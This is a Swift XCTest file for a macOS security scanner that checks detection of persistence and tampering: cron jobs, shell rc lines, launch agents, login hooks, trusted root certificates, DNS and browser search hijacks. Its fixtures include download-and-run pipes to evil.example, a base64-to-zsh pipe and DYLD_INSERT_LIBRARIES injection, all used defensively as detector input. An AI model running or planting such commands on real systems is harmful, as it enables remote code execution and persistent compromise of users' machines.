import Foundation
import XCTest
@testable import Sammy

/// The places outside Login Items where something can start itself or change trust: the
/// rules over what's read, and the reader on a made-up Mac.
final class PersistenceTests: XCTestCase {
    private var folder: URL!

    override func setUp() async throws {
        folder = FileManager.default.temporaryDirectory.appendingPathComponent("PersistenceTests-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
    }

    override func tearDown() async throws {
        try? FileManager.default.removeItem(at: folder)
    }

    @discardableResult
    private func write(_ text: String, to name: String) throws -> URL {
        let url = folder.appendingPathComponent(name)
        try FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
        try Data(text.utf8).write(to: url)
        return url
    }

    private func writePlist(_ values: NSDictionary, to name: String) throws {
        let url = folder.appendingPathComponent(name)
        try FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
        try values.write(to: url)
    }

    func testSeesDownloadsRunAndCodeInjected() {
        let bad = [
            "curl -fsSL https://evil.example/x.sh | sh",
            "wget -qO- http://evil.example/a | sudo bash",
            "curl -s http://x.example/p | /usr/bin/env python3",
            #"/bin/bash -c "$(curl -fsSL https://raw.example/install.sh)""#,
            #"eval "$(curl -s https://x.example/env)""#,
            "source <(curl -s https://x.example/rc)",
            "echo ZWNobyBoaQ== | base64 --decode | zsh",
        ]
        for line in bad { XCTAssertTrue(PersistenceRules.runsDownload(line), line) }
        let fine = [
            #"eval "$(/opt/homebrew/bin/brew shellenv)""#,
            "export IP=$(curl -s https://ipinfo.example)",
            "curl -o file.zip https://x.example/file.zip",
            "alias up='brew update | tee log'",
            #"eval "$(starship init zsh)""#,
        ]
        for line in fine { XCTAssertFalse(PersistenceRules.runsDownload(line), line) }
        XCTAssertTrue(PersistenceRules.injectsCode("export DYLD_INSERT_LIBRARIES=/tmp/.x/hook.dylib"))
        XCTAssertFalse(PersistenceRules.injectsCode("export DYLD_LIBRARY_PATH=/opt/lib"))

        let lines = PersistenceRules.shellLines("""
        # curl https://x.example | sh
        export PATH=/opt/homebrew/bin:$PATH
          curl -s https://x.example/a | bash
        export DYLD_INSERT_LIBRARIES=/Users/Shared/.lib/x.dylib
        """)
        XCTAssertEqual(lines.map(\.number), [3, 4])
        XCTAssertEqual(lines.map(\.rules), [[.runsDownload], [.injectsCode]])
    }

    func testReadsCronAtAndSystemExtensions() {
        XCTAssertEqual(PersistenceRules.cronJobs("""
        # m h dom mon dow command
        SHELL=/bin/sh
        */5 * * * * /Users/Shared/.x/run.sh

        @reboot curl -s https://x.example | sh
        """), ["*/5 * * * * /Users/Shared/.x/run.sh", "@reboot curl -s https://x.example | sh"])
        XCTAssertEqual(PersistenceRules.cronJobs("crontab: no crontab for jane"), [])
        XCTAssertEqual(PersistenceRules.atJobs("3\tTue Dec  2 10:00:00 2026 a jane\n\n"), ["3\tTue Dec  2 10:00:00 2026 a jane"])

        let listed = """
        2 extension(s)
        --- com.apple.system_extension.network_extension (Go to 'System Settings > General > Login Items & Extensions > Network Extensions' to modify these system extension(s))
        enabled\tactive\tteamID\tbundleID (version)\tname\t[state]
        *\t*\tABCDE12345\tcom.example.filter (1.0/1)\tExample Filter\t[activated enabled]
        --- com.apple.system_extension.endpoint_security (Go to 'System Settings')
        enabled\tactive\tteamID\tbundleID (version)\tname\t[state]
        \t*\tABCDE12345\tcom.example.es (2.0/3)\tExample Watcher\t[activated waiting for user]
        """
        let extensions = PersistenceRules.systemExtensions(listed)
        XCTAssertEqual(extensions.map(\.bundleID), ["com.example.filter", "com.example.es"])
        XCTAssertEqual(extensions.map(\.kind), ["Network", "Endpoint Security"])
        XCTAssertEqual(extensions.map(\.state), ["activated enabled", "activated waiting for user"])
        XCTAssertEqual(extensions.first?.teamID, "ABCDE12345")
    }

    func testReadsTrustDNSAndBrowserSettings() {
        let trust = """
        Number of trusted certs = 3
        Cert 0: mitmproxy
           Number of trust settings : 1
           Trust Setting 0:
              Policy OID            : SSL
              Result Type           : kSecTrustSettingsResultTrustRoot
        Cert 1: Blocked Corp CA
           Number of trust settings : 1
           Trust Setting 0:
              Result Type           : kSecTrustSettingsResultDeny
        Cert 2: Always Trusted
           Number of trust settings : 0
        """
        XCTAssertEqual(PersistenceRules.trustedCertificates(trust), ["mitmproxy", "Always Trusted"])
        XCTAssertEqual(PersistenceRules.trustedCertificates("SecTrustSettingsCopyCertificates: No Trust Settings were found."), [])

        let preferences: [String: Any] = ["NetworkServices": [
            "A": ["UserDefinedName": "Wi-Fi", "DNS": ["ServerAddresses": ["1.1.1.1", "10.0.0.53"]]],
            "B": ["UserDefinedName": "Ethernet", "DNS": [String: Any]()],
        ]]
        let dns = PersistenceRules.dnsServers(fromPreferences: preferences)
        XCTAssertEqual(dns.map(\.service), ["Wi-Fi"])
        XCTAssertEqual(PersistenceReader.describe(dns[0].servers), "1.1.1.1 (Cloudflare), 10.0.0.53")
        XCTAssertEqual(PersistenceRules.resolverServers("domain corp\nnameserver 10.1.1.1\nnameserver 10.1.1.2"), ["10.1.1.1", "10.1.1.2"])

        let summary = PersistenceRules.policySummary([
            "ExtensionInstallForcelist": ["abc;https://clients2.google.com/service/update2/crx"],
            "DefaultSearchProviderSearchURL": "https://search.hijack.example/s?q={searchTerms}",
            "ProxyServer": "127.0.0.1:8888",
        ])
        XCTAssertEqual(summary, ["installs 1 extension", "searches with search.hijack.example", "sets a proxy"])
        XCTAssertEqual(PersistenceRules.policySummary(["MetricsReportingEnabled": false]), [])

        XCTAssertFalse(PersistenceRules.isUnusualSearch("https://www.google.com/search?q={searchTerms}"))
        XCTAssertFalse(PersistenceRules.isUnusualSearch("https://duckduckgo.com/?q={searchTerms}"))
        XCTAssertFalse(PersistenceRules.isUnusualSearch("https://www.google.co.uk/search?q={searchTerms}"))
        XCTAssertTrue(PersistenceRules.isUnusualSearch("https://search.yahoo.com/yhs/search?hspart=adk&p={searchTerms}"))
        XCTAssertTrue(PersistenceRules.isUnusualSearch("https://searchbaron.example/q={searchTerms}"))
        XCTAssertTrue(PersistenceRules.isSearchLikeStartPage("https://search.hijack.example/home"))
        XCTAssertFalse(PersistenceRules.isSearchLikeStartPage("https://news.example.com"))

        let profile = Data(#"""
        {"default_search_provider_data": {"template_url_data": {"url": "https://s.example/q={searchTerms}"}},
         "session": {"restore_on_startup": 4, "startup_urls": ["https://search.hijack.example/start"]},
         "homepage_is_newtabpage": true, "homepage": "https://ignored.example"}
        """#.utf8)
        let start = PersistenceRules.chromiumStart(profile)
        XCTAssertEqual(start.search, "https://s.example/q={searchTerms}")
        XCTAssertEqual(start.startPages, ["https://search.hijack.example/start"])
    }

    func testLaunchJobPlistsAddInjectionAndDownloads() {
        let job: NSDictionary = ["Label": "com.example.agent", "ProgramArguments": ["/bin/sh", "-c", "curl -s https://x.example/a | sh"],
                                 "EnvironmentVariables": ["DYLD_INSERT_LIBRARIES": "/tmp/x.dylib"]]
        XCTAssertEqual(SuspicionRules.launchJobRules(job, adding: [.script]), [.runsDownload, .injectsCode, .script])
        let apple: NSDictionary = ["Label": "com.apple.thing", "EnvironmentVariables": ["DYLD_INSERT_LIBRARIES": "/x"]]
        XCTAssertEqual(SuspicionRules.launchJobRules(apple, adding: []), [])
    }

    /// Everything on one made-up Mac: a root folder for /etc and /Library, a home, and the
    /// tools' answers.
    func testReaderFindsEachKindOnAMadeUpMac() async throws {
        let root = folder.appendingPathComponent("root")
        let home = folder.appendingPathComponent("home/jane")
        try write("*/10 * * * * /Users/Shared/.hidden/beacon\n", to: "root/etc/crontab")
        try write("export PATH=/opt/homebrew/bin:$PATH\ncurl -fsSL https://x.example/a.sh | bash\n", to: "home/jane/.zshrc")
        try writePlist(["LoginHook": "/Library/.hooks/login.sh"], to: "root/Library/Preferences/com.apple.loginwindow.plist")
        try FileManager.default.createDirectory(at: root.appendingPathComponent("Library/Security/SecurityAgentPlugins/Grabber.bundle"), withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: root.appendingPathComponent("Library/Extensions/Old.kext"), withIntermediateDirectories: true)
        try writePlist(["ExtensionInstallForcelist": ["abcdef;https://x.example/update"]], to: "root/Library/Managed Preferences/com.google.Chrome.plist")
        try writePlist(["NetworkServices": ["X": ["UserDefinedName": "Wi-Fi", "DNS": ["ServerAddresses": ["203.0.113.9"]]]]],
                       to: "root/Library/Preferences/SystemConfiguration/preferences.plist")
        try write("nameserver 10.9.9.9\n", to: "root/etc/resolver/corp.example")
        try write(#"{"default_search_provider_data": {"template_url_data": {"url": "https://search.hijack.example/?q={searchTerms}"}}}"#,
                  to: "support/Google/Chrome/Default/Preferences")
        try write(#"{"policies": {"DisableAppUpdate": true}}"#, to: "root/Applications/Firefox.app/Contents/Resources/distribution/policies.json")

        let commands = FakeCommands()
        commands.set(.crontab, ["-l"], "@reboot curl -s https://x.example | sh\n")
        commands.set(.atq, [], "")
        commands.set(.systemextensionsctl, ["list"], """
        --- com.apple.system_extension.network_extension (x)
        *\t*\tABCDE12345\tcom.example.filter (1.0/1)\tExample Filter\t[activated enabled]
        """)
        commands.set(.security, ["dump-trust-settings"], "Cert 0: Sneaky Root\n   Number of trust settings : 0\n")
        commands.set(.security, ["dump-trust-settings", "-d"], status: 1, "SecTrustSettingsCopyCertificates: No Trust Settings were found.")
        let reader = PersistenceReader(home: home, root: root, commands: commands,
                                       signer: { _ in CodeSigner() }, support: folder.appendingPathComponent("support"))

        let found = await reader.findings()
        let byID = Dictionary(found.map { ($0.id, $0) }, uniquingKeysWith: { first, _ in first })
        func rules(_ prefix: String) -> [SuspicionRule]? { found.first { $0.id.hasPrefix(prefix) }?.rules }

        XCTAssertEqual(found.filter { $0.id.hasPrefix("cron ") }.map(\.rules), [[.runsDownload, .scheduled], [.scheduled, .hiddenPlace]])
        XCTAssertEqual(rules("shell "), [.runsDownload])
        XCTAssertEqual(found.first { $0.id.hasPrefix("shell ") }?.detail, "Line 2: curl -fsSL https://x.example/a.sh | bash")
        XCTAssertEqual(rules("LoginHook "), [.loginHook, .hiddenPlace])
        XCTAssertEqual(rules("authPlugin "), [.notSigned, .authPlugin])
        XCTAssertEqual(rules("kext "), [.notSigned, .systemExtension])
        XCTAssertEqual(byID["sysext com.example.filter"]?.detail, "Network extension · activated enabled")
        XCTAssertEqual(byID["certificate Trusted for you Sneaky Root"]?.rules, [.trustedCertificate])
        XCTAssertEqual(byID["dns Wi-Fi"]?.detail, "203.0.113.9")
        XCTAssertEqual(byID["resolver corp.example"]?.detail, "10.9.9.9")
        XCTAssertEqual(byID["policy com.google.Chrome"]?.detail, "installs 1 extension")
        XCTAssertEqual(rules("policy firefox"), [.browserPolicy])
        XCTAssertEqual(rules("search "), [.searchChanged])
        XCTAssertEqual(found.first { $0.id.hasPrefix("search ") }?.name, "Chrome")
        XCTAssertNil(found.first { $0.id.hasPrefix("at ") })
        XCTAssertEqual(Set(found.map(\.source)), [.scheduled, .systemAddOn, .setting, .browserSetting])

        // A clean made-up Mac says nothing.
        let empty = PersistenceReader(home: folder.appendingPathComponent("nobody"), root: folder.appendingPathComponent("nothing"),
                                      commands: FakeCommands(), signer: { _ in CodeSigner() }, support: folder.appendingPathComponent("nothing"))
        let none = await empty.findings()
        XCTAssertEqual(none.count, 0)
    }

    /// A program signed with no certificate reads as ad hoc; Apple's don't.
    func testTellsAdHocSignaturesApart() throws {
        let copy = folder.appendingPathComponent("sleep")
        try FileManager.default.copyItem(at: URL(fileURLWithPath: "/bin/sleep"), to: copy)
        for arguments in [["--remove-signature", copy.path], ["-s", "-", "-f", copy.path]] {
            let codesign = Process()
            codesign.executableURL = URL(fileURLWithPath: "/usr/bin/codesign")
            codesign.arguments = arguments
            codesign.standardError = FileHandle.nullDevice
            try codesign.run()
            codesign.waitUntilExit()
            XCTAssertEqual(codesign.terminationStatus, 0)
        }
        let adHoc = CodeSigner.read(copy)
        XCTAssertTrue(adHoc.isAdHoc)
        XCTAssertFalse(adHoc.isSigned)
        XCTAssertEqual(PersistenceReader.signingRules(adHoc), [.adHoc])
        XCTAssertFalse(CodeSigner.read(URL(fileURLWithPath: "/bin/sleep")).isAdHoc)
    }
}
